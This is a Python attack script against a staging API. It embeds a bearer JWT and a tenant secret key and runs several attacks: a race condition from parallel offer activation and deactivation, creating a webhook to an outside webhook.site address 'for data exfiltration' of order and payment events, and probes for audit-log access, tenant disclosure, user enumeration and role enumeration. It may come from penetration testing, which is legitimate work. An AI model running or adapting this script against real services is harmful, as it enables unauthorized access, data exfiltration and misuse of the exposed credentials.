import requests
import json
from concurrent.futures import ThreadPoolExecutor, as_completed
import time

JWT = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6IkRNaEdmT2NPVDQ3ZUN3ekNOWHZLdGxHa3Q2OEIzTzBRIn0.eyJhdWQiOiJiZDQyNzlkYS03ZWE1LTQ3ZDAtODFlZS04M2U5NzI5YmQ5MTEiLCJleHAiOjE3NzA1ODE0MDQsImlhdCI6MTc3MDU3NzgwNCwiaXNzIjoibG9naW4uc3RhZ2luZy1lbnZpc28uaW8iLCJzdWIiOiI4ODU1Y2U0NS1iNzY0LTRhNDctOGQyYy1lNWIxYjIwZDViMWIiLCJqdGkiOiIxNzIyMzEwMi0xZmQ4LTQzOTItODBhOS0xYzAyMzI1NDRkYTAiLCJhdXRoZW50aWNhdGlvblR5cGUiOiJSRUZSRVNIX1RPS0VOIiwidHR5IjoiYXQiLCJlbWFpbCI6ImdhdWNoaWl5QGludGlncml0aS5tZSIsImVtYWlsX3ZlcmlmaWVkIjp0cnVlLCJwcmVmZXJyZWRfdXNlcm5hbWUiOiJnYXVjaGlpeUBpbnRpZ3JpdGkubWUiLCJyb2xlcyI6WyJkZWZhdWx0IHVzZXIgcm9sZSJdLCJhdXRoX3RpbWUiOjE3NzA1NzU5NjgsInNjb3BlIjoib3BlbmlkIG9mZmxpbmVfYWNjZXNzIiwiYXBwbGljYXRpb25JZCI6ImJkNDI3OWRhLTdlYTUtNDdkMC04MWVlLTgzZTk3MjliZDkxMSIsInRpZCI6IjRkZmIyMmQ2LTVhYzMtNDg5Mi1iZmYyLTZhZjY2NjA4ZmRlOCIsInNpZCI6IjZkMGIxNGY5LTI3MzktNGFmMC05MmJmLWE0ZDY1NzAyNDYwOSIsImxhc3ROYW1lIjoiVEVTVCIsImN1c3RvbTp0d29mYWN0b3IiOmZhbHNlLCJjdXN0b206c3NvX3RlbmFudGlkIjowLCJjdXN0b206dXNlcmlkIjoiOTE1MyIsImN1c3RvbTpsYW5ndWFnZSI6ImVuIiwiY3VzdG9tOmlkZW50aXR5cHJvdmlkZXJpZCI6MCwiZmlyc3ROYW1lIjoiR0FVQ0hJSVkiLCJjdXN0b206dGVuYW50aWQiOiIyNDU5IiwibmFtZSI6IkdBVUNISUlZIFRFU1QiLCJjdXN0b206cGVybWlzc2lvbnMiOiJcdTAwMDEiLCJndHkiOlsiYXV0aG9yaXphdGlvbl9jb2RlIiwicmVmcmVzaF90b2tlbiJdfQ.ViopOXQkV3Hjqlx74GuD0PsZkaTvjqPuIZFYyBxtD6U'
KEY = '0L9t62StCEGkIW5mOu8JvQ=='
def h(): return {'Authorization': f'Bearer {JWT}', 'x-tenantsecretkey': KEY, 'Content-Type': 'application/json'}
BASE = 'https://api.staging-enviso.io'
OFFER = 287532

print('=' * 70)
print('RACE CONDITION / STATE DESYNC ATTACK')
print('=' * 70)
print()

# Attack 1: Parallel activation/deactivation
print('[1] Race: Parallel activate/deactivate')
def activate():
    return ('activate', requests.post(f'{BASE}/offercenterapi/v2/offers/{OFFER}/activate?enabledirectchannel=true', headers=h(), timeout=10).status_code)

def deactivate():
    return ('deactivate', requests.post(f'{BASE}/offercenterapi/v2/offers/{OFFER}/deactivate', headers=h(), timeout=10).status_code)

try:
    with ThreadPoolExecutor(max_workers=10) as ex:
        futures = [ex.submit(activate) for _ in range(5)] + [ex.submit(deactivate) for _ in range(5)]
        results = [f.result() for f in as_completed(futures)]
        for r in results:
            print(f'  {r[0]}: {r[1]}')
except Exception as e:
    print(f'  Error: {e}')

# Check final state
r = requests.get(f'{BASE}/offercenterapi/v3/offers/{OFFER}', headers=h())
print(f'Final state: {r.status_code}')

print()
print('[2] Testing webhook creation for data exfiltration')
webhook_payload = {
    'url': 'https://webhook.site/test-enviso',
    'events': ['order.created', 'payment.captured']
}
r = requests.post(f'{BASE}/webhookcenterapi/v1/webhooks', headers=h(), json=webhook_payload)
print(f'Create webhook: {r.status_code}')
if r.status_code in [200, 201]:
    print('  [!] Webhook created!')
    print(f'  {r.text[:200]}')

# Get current webhooks
r = requests.get(f'{BASE}/webhookcenterapi/v1/webhooks?perpage=25', headers=h())
print(f'List webhooks: {r.status_code}')
if r.status_code == 200:
    print(f'  {r.text[:300]}')

print()
print('[3] Testing audit log access (information disclosure)')
r = requests.post(f'{BASE}/auditcenterapi/v1/audittrails/search', headers=h(), json={
    'startDate': '2026-01-01',
    'endDate': '2026-02-28',
    'pageSize': 10
})
print(f'Audit search: {r.status_code}')
if r.status_code == 200:
    data = r.json()
    items = data.get('items', [])
    print(f'  Found {len(items)} audit entries')
    if items:
        print(f'  Sample: {json.dumps(items[0])[:300]}')

print()
print('[4] Testing tenant info disclosure')
r = requests.get(f'{BASE}/systemcenterapi/v1/tenants/findbykey?key={KEY}', headers=h())
print(f'Tenant info: {r.status_code}')
if r.status_code == 200:
    print(f'  {r.text[:300]}')

print()
print('[5] Testing user enumeration')
for uid in [9152, 9153, 9154, 1, 100]:
    r = requests.get(f'{BASE}/systemcenterapi/v1/users/{uid}', headers=h())
    print(f'  User {uid}: {r.status_code}')
    if r.status_code == 200 and uid != 9153:
        print(f'    [!] Can view other user: {r.text[:100]}')

print()
print('[6] Testing role enumeration')
r = requests.get(f'{BASE}/systemcenterapi/v1/roles?page=0&perpage=500', headers=h())
print(f'Roles: {r.status_code}')
if r.status_code == 200:
    data = r.json()
    items = data.get('items', data) if isinstance(data, dict) else data
    if isinstance(items, list):
        print(f'  Found {len(items)} roles')
